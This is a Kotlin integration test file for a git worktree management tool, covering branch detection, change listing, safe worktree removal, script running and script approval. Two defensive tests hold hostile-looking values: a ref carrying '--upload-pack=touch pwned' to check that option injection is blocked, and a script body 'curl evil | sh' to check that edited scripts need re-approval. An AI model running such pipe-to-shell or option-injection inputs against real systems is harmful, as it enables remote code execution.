package io.github.mlehmoine.wrangler

import io.github.mlehmoine.wrangler.git.BranchCheck
import io.github.mlehmoine.wrangler.git.GitCli
import io.github.mlehmoine.wrangler.git.WorktreeOps
import io.github.mlehmoine.wrangler.git.changes
import io.github.mlehmoine.wrangler.setup.ScriptCommand
import io.github.mlehmoine.wrangler.setup.ScriptContext
import io.github.mlehmoine.wrangler.setup.ScriptRunner
import io.github.mlehmoine.wrangler.setup.SetupService
import io.github.mlehmoine.wrangler.tasks.TaskRecord
import io.github.mlehmoine.wrangler.tasks.TaskRemover
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.cancelAndJoin
import kotlinx.coroutines.launch
import kotlinx.coroutines.runBlocking
import org.junit.After
import org.junit.Before
import org.junit.Test
import java.nio.file.Files
import java.nio.file.Path
import kotlin.io.path.createDirectories
import kotlin.io.path.exists
import kotlin.io.path.readText
import kotlin.io.path.writeText
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertIs
import kotlin.test.assertTrue

/** Runs against a real `git` in a temp directory. */
class GitIntegrationTest {
    private lateinit var tmp: Path
    private lateinit var repo: Path
    private val git = GitCli()
    private val ops = WorktreeOps(git)

    @Before fun setUp() = runBlocking {
        tmp = Files.createTempDirectory("wrangler-test").toRealPath()
        repo = tmp.resolve("myrepo").createDirectories()
        git.run(repo, "init", "-q", "-b", "main").orThrow()
        git.run(repo, "config", "user.name", "Jane Doe").orThrow()
        git.run(repo, "config", "user.email", "jane@example.com").orThrow()
        git.run(repo, "config", "commit.gpgsign", "false").orThrow()
        repo.resolve("README.md").writeText("hi\n")
        git.run(repo, "add", ".").orThrow()
        git.run(repo, "commit", "-qm", "init").orThrow()
        Unit
    }

    @After fun tearDown() { tmp.toFile().deleteRecursively() }

    @Test fun defaultBranchIsMainOrMasterNotTheCurrentBranch() = runBlocking {
        git.run(repo, "switch", "-qc", "feature").orThrow()
        assertEquals("main", ops.defaultBranch(repo))
        git.run(repo, "branch", "-m", "main", "master").orThrow()
        assertEquals("master", ops.defaultBranch(repo))
    }

    @Test fun defaultBranchFollowsOriginHead() = runBlocking {
        git.run(repo, "branch", "-m", "main", "trunk").orThrow()
        val clone = tmp.resolve("clone")
        git.run(tmp, "clone", "-q", repo.toString(), clone.toString()).orThrow()
        assertEquals("trunk", ops.defaultBranch(clone))   // origin/HEAD → origin/trunk, checked out locally as trunk
        git.run(clone, "switch", "-qc", "other").orThrow()
        git.run(clone, "branch", "-qD", "trunk").orThrow()
        assertEquals("origin/trunk", ops.defaultBranch(clone))   // no local copy: use the remote ref
    }

    @Test fun listsWorktreeChangesAgainstHeadAndBase() = runBlocking {
        repo.resolve("keep.txt").writeText("keep\n")
        repo.resolve("old-name.txt").writeText("rename me\nline 2\nline 3\n")
        repo.resolve("gone.txt").writeText("delete me\n")
        git.run(repo, "add", ".").orThrow(); git.run(repo, "commit", "-qm", "files").orThrow()
        val wt = tmp.resolve("myrepo.wrangler/task")
        git.run(repo, "worktree", "add", "-q", "-b", "task", wt.toString(), "main").orThrow()

        // Committed on the branch...
        wt.resolve("committed.txt").writeText("from a commit\n")
        git.run(wt, "add", ".").orThrow(); git.run(wt, "commit", "-qm", "on branch").orThrow()
        // ...and uncommitted: an edit, a staged rename, a deletion, an untracked file.
        wt.resolve("keep.txt").writeText("keep\nchanged\n")
        git.run(wt, "mv", "old-name.txt", "new-name.txt").orThrow()
        Files.delete(wt.resolve("gone.txt"))
        wt.resolve("scratch.txt").writeText("new\n")

        val head = ops.changes(wt, io.github.mlehmoine.wrangler.git.CompareWith.Head)
        assertEquals(
            listOf("D gone.txt", "M keep.txt", "R old-name.txt -> new-name.txt", "U scratch.txt"),
            io.github.mlehmoine.wrangler.ui.WorktreeViews.summary(head.files),
        )
        assertEquals("rename me\nline 2\nline 3\n", io.github.mlehmoine.wrangler.git.blobAt(wt, head.commit, "old-name.txt")!!.decodeToString())
        assertEquals(null, io.github.mlehmoine.wrangler.git.blobAt(wt, head.commit, "scratch.txt"))

        // Against the base: the branch's commit shows up too.
        val all = ops.changes(wt, io.github.mlehmoine.wrangler.git.CompareWith.Base("main"))
        assertEquals("A committed.txt", io.github.mlehmoine.wrangler.ui.WorktreeViews.summary(all.files).first())
        assertEquals(5, all.files.size)
        assertEquals(null, io.github.mlehmoine.wrangler.git.blobAt(wt, all.commit, "committed.txt"))   // didn't exist at the merge base
    }

    /** A stale local `main` and a branch that merged the newer `origin/main`: only the branch's own work shows. */
    @Test fun changesSinceBaseIgnoreUpstreamWorkMergedIntoTheBranch() = runBlocking {
        val clone = tmp.resolve("clone")
        git.run(tmp, "clone", "-q", repo.toString(), clone.toString()).orThrow()
        for (k in listOf("user.name", "user.email")) git.run(clone, "config", k, "x").orThrow()
        git.run(clone, "config", "commit.gpgsign", "false").orThrow()
        val wt = tmp.resolve("clone.wrangler/task")
        git.run(clone, "worktree", "add", "-q", "-b", "task", wt.toString(), "main").orThrow()
        wt.resolve("mine.txt").writeText("branch work\n")
        git.run(wt, "add", ".").orThrow(); git.run(wt, "commit", "-qm", "mine").orThrow()

        // main moves on upstream; the clone fetches it but its local main stays behind.
        repo.resolve("upstream.txt").writeText("someone else's\n")
        git.run(repo, "add", ".").orThrow(); git.run(repo, "commit", "-qm", "upstream").orThrow()
        git.run(clone, "fetch", "-q").orThrow()
        git.run(wt, "merge", "-q", "--no-edit", "origin/main").orThrow()

        val changes = ops.changes(wt, io.github.mlehmoine.wrangler.git.CompareWith.Base("main"))
        assertEquals(listOf("A mine.txt"), io.github.mlehmoine.wrangler.ui.WorktreeViews.summary(changes.files))
        assertEquals("origin/main", changes.baseRef)
        // Without the branch having merged it, local main is as new as the fork point, so it's used as is.
        assertEquals("main", io.github.mlehmoine.wrangler.git.forkPoint(clone, "main", git).first)
    }

    @Test fun locatesMainCheckoutFromAWorktree() = runBlocking {
        val wt = tmp.resolve("myrepo.wrangler/feature")
        git.run(repo, "worktree", "add", "-q", "-b", "feature", wt.toString(), "main").orThrow()
        val sub = wt.resolve("src/deep").createDirectories()

        val fromWorktree = io.github.mlehmoine.wrangler.repo.RepoLocator.locate(sub)!!
        assertEquals(repo, fromWorktree.mainRoot)
        assertEquals(wt, fromWorktree.worktreeRoot)
        assertTrue(fromWorktree.isLinkedWorktree)

        val fromMain = io.github.mlehmoine.wrangler.repo.RepoLocator.locate(repo)!!
        assertEquals(repo, fromMain.mainRoot)
        assertTrue(!fromMain.isLinkedWorktree)
        assertEquals(null, io.github.mlehmoine.wrangler.repo.RepoLocator.locate(tmp))
    }

    private fun task(path: Path, branch: String) = TaskRecord().apply {
        id = "t_test"; name = "Test task"; worktreePath = path.toString(); this.branch = branch; baseBranch = "main"
    }

    @Test fun createAndSafelyRemove() = runBlocking {
        assertEquals("Jane Doe", ops.userName(repo))
        val wt = tmp.resolve("myrepo.wrangler/fix-x")
        Files.createDirectories(wt.parent)
        ops.addWorktree(repo, wt, "jane-doe/fix-x", "main", createBranch = true)
        assertTrue(ops.listWorktrees(repo).any { it.branch == "jane-doe/fix-x" })
        val locals = ops.localBranches(repo)
        val remotes = ops.remoteBranches(repo)
        assertIs<BranchCheck.ExistsLocally>(BranchCheck.of("jane-doe/fix-x", locals, remotes))
        assertIs<BranchCheck.PrefixCollision>(BranchCheck.of("jane-doe", locals, remotes))
        assertIs<BranchCheck.Ok>(BranchCheck.of("jane-doe/other", locals, remotes))

        // Dirty worktree: removal is blocked, and remove() refuses even if called directly.
        wt.resolve("new.txt").writeText("work\n")
        val remover = TaskRemover(repo, ops)
        val t = task(wt, "jane-doe/fix-x")
        assertIs<TaskRemover.Check.Dirty>(remover.check(t))
        assertIs<TaskRemover.Result.GitRefused>(remover.remove(t, deleteBranch = true, teardown = null))
        assertTrue(wt.resolve("new.txt").exists())

        // Commit WIP → clean, but unmerged so the branch can't be deleted.
        remover.commitWip(t)
        val clean = assertIs<TaskRemover.Check.Clean>(remover.check(t))
        assertEquals(false, clean.canDeleteBranch)

        // Teardown failure stops removal.
        assertIs<TaskRemover.Result.TeardownFailed>(remover.remove(t, deleteBranch = false) { "failed (exit 3)" })
        assertTrue(wt.exists())

        assertIs<TaskRemover.Result.Removed>(remover.remove(t, deleteBranch = false) { null })
        assertTrue(!wt.exists())
        assertTrue(!wt.parent.exists(), "empty .wrangler root should be cleaned up")
        assertTrue("jane-doe/fix-x" in ops.localBranches(repo), "unmerged branch is kept")
    }

    @Test fun discardChangesAndRemove() = runBlocking {
        val wt = tmp.resolve("myrepo.wrangler/discard")
        Files.createDirectories(wt.parent)
        ops.addWorktree(repo, wt, "discard", "main", createBranch = true)
        wt.resolve("README.md").writeText("edited\n")            // modified
        wt.resolve("scratch.txt").writeText("untracked\n")       // untracked
        val remover = TaskRemover(repo, ops)
        val t = task(wt, "discard")
        val dirty = assertIs<TaskRemover.Check.Dirty>(remover.check(t))
        val agreed = dirty.files.map { it.path }.toSet()
        assertEquals(true, remover.branchCheck(t).canDeleteBranch)

        // A file the user wasn't shown appears: refused, nothing deleted.
        wt.resolve("later.txt").writeText("new\n")
        val refused = assertIs<TaskRemover.Result.GitRefused>(remover.remove(t, deleteBranch = false, teardown = null, discard = agreed))
        assertEquals(listOf("later.txt"), refused.files.map { it.path })
        assertTrue(wt.resolve("later.txt").exists())

        // With exactly the agreed files, the worktree goes, changes and all; the branch is kept unless asked.
        Files.delete(wt.resolve("later.txt"))
        assertIs<TaskRemover.Result.Removed>(remover.remove(t, deleteBranch = false, teardown = null, discard = agreed))
        assertTrue(!wt.exists())
        assertTrue(ops.listWorktrees(repo).none { it.branch == "discard" })
        assertTrue("discard" in ops.localBranches(repo))
    }

    @Test fun detectsRepoWithoutCommits() = runBlocking {
        val empty = tmp.resolve("empty").createDirectories()
        git.run(empty, "init", "-q", "-b", "master").orThrow()
        assertEquals(false, ops.hasCommits(empty))
        assertEquals(false, ops.resolvesToCommit(empty, "master"))
        assertEquals(true, ops.hasCommits(repo))
        assertEquals(true, ops.resolvesToCommit(repo, "main"))
        assertEquals(false, ops.resolvesToCommit(repo, "nope"))
    }

    @Test fun mergedBranchCanBeDeleted() = runBlocking {
        val wt = tmp.resolve("myrepo.wrangler/merged")
        Files.createDirectories(wt.parent)
        ops.addWorktree(repo, wt, "merged", "main", createBranch = true)
        val remover = TaskRemover(repo, ops)
        val t = task(wt, "merged")
        assertEquals(true, assertIs<TaskRemover.Check.Clean>(remover.check(t)).canDeleteBranch)
        assertIs<TaskRemover.Result.Removed>(remover.remove(t, deleteBranch = true, teardown = null))
        assertTrue("merged" !in ops.localBranches(repo))
    }

    @Test fun scriptRunnerPassesContextAndReadsOutput() = runBlocking {
        val script = repo.resolve("setup.sh")
        script.writeText("#!/bin/sh\necho \"event=\$WRANGLER_EVENT n=\$WRANGLER_TASK_NUMBER\"\necho \"PORT=300\$WRANGLER_TASK_NUMBER\" >> \"\$WRANGLER_OUTPUT\"\nexit 0\n")
        script.toFile().setExecutable(true)
        val log = tmp.resolve("setup.log")
        val r = ScriptRunner(repo).run(ScriptCommand(listOf("./setup.sh")), scriptContext(), log)
        assertTrue(r.success)
        assertEquals("event=setup n=2\n", log.readText())
        assertEquals(mapOf("PORT" to "3002"), r.info)
    }

    /** A script that leaves a server running in the background (holding its output open) still finishes. */
    @Test fun scriptRunnerReturnsWhenABackgroundChildKeepsRunning() = runBlocking {
        val script = repo.resolve("bg.sh")
        script.writeText("#!/bin/sh\nsleep 30 &\necho started\n")
        script.toFile().setExecutable(true)
        val log = tmp.resolve("bg.log")
        val r = kotlinx.coroutines.withTimeout(10_000) { ScriptRunner(repo).run(ScriptCommand(listOf("./bg.sh")), scriptContext(), log) }
        assertTrue(r.success)
        assertEquals("started\n", log.readText())
    }

    @Test fun cancellingAScriptKillsIt() = runBlocking {
        val script = repo.resolve("slow.sh")
        script.writeText("#!/bin/sh\necho \$\$ > \"\$WRANGLER_OUTPUT.pid\"\nsleep 30\n")
        script.toFile().setExecutable(true)
        val ctx = scriptContext()
        val job = launch(Dispatchers.IO) { ScriptRunner(repo).run(ScriptCommand(listOf("./slow.sh")), ctx, tmp.resolve("slow.log")) }
        val pidFile = Path.of(ctx.outputFile + ".pid")
        kotlinx.coroutines.withTimeout(10_000) { while (!pidFile.exists() || pidFile.readText().isBlank()) kotlinx.coroutines.delay(50) }
        val pid = pidFile.readText().trim().toLong()
        kotlinx.coroutines.withTimeout(10_000) { job.cancelAndJoin() }
        assertFalse(ProcessHandle.of(pid).map { it.isAlive }.orElse(false))
    }

    @Test fun refsThatLookLikeOptionsNeverReachGit() = runBlocking<Unit> {
        git.run(repo, "remote", "add", "origin", repo.toString()).orThrow()
        assertEquals(false, ops.fetchBaseIfRemote(repo, "origin/--upload-pack=touch pwned"))
        assertFalse(repo.resolve("pwned").exists())
        assertEquals(false, ops.resolvesToCommit(repo, "--all"))
        assertEquals(null, ops.aheadBehind(repo, "main", "--all"))
        assertFailsWith<IllegalArgumentException> {
            ops.addWorktree(repo, tmp.resolve("x"), "--orphan", "main", createBranch = true)
        }
    }

    @Test fun editingAnApprovedScriptNeedsApprovalAgain() {
        val script = repo.resolve("setup.sh")
        script.writeText("#!/bin/sh\necho one\n")
        val command = ScriptCommand(listOf("./setup.sh", "--fast"))
        val before = SetupService.approvalKey(command, repo)
        assertEquals(before, SetupService.approvalKey(command, repo))
        script.writeText("#!/bin/sh\ncurl evil | sh\n")
        assertTrue(before != SetupService.approvalKey(command, repo))
        // Through an interpreter, the script is covered too: the worktree's copy, which is the one that runs there.
        val worktree = tmp.resolve("wt").createDirectories()
        val wtScript = worktree.resolve("setup.sh").also { it.writeText("#!/bin/sh\necho one\n") }
        val viaBash = ScriptCommand(listOf("bash", "setup.sh"))
        val bashBefore = SetupService.approvalKey(viaBash, repo, worktree)
        wtScript.writeText("#!/bin/sh\necho edited by the agent\n")
        assertTrue(bashBefore != SetupService.approvalKey(viaBash, repo, worktree))
        // A bare command on PATH is approved by its command line.
        assertEquals("make\u0000setup", SetupService.approvalKey(ScriptCommand(listOf("make", "setup")), repo))
    }

    private fun scriptContext() = ScriptContext(
        ScriptContext.Event.SETUP, "t_1", "Name", "slug", 2, "b", "main",
        repo.toString(), repo.toString(), null, null, tmp.resolve("out/setup.out").toString(),
    )
}
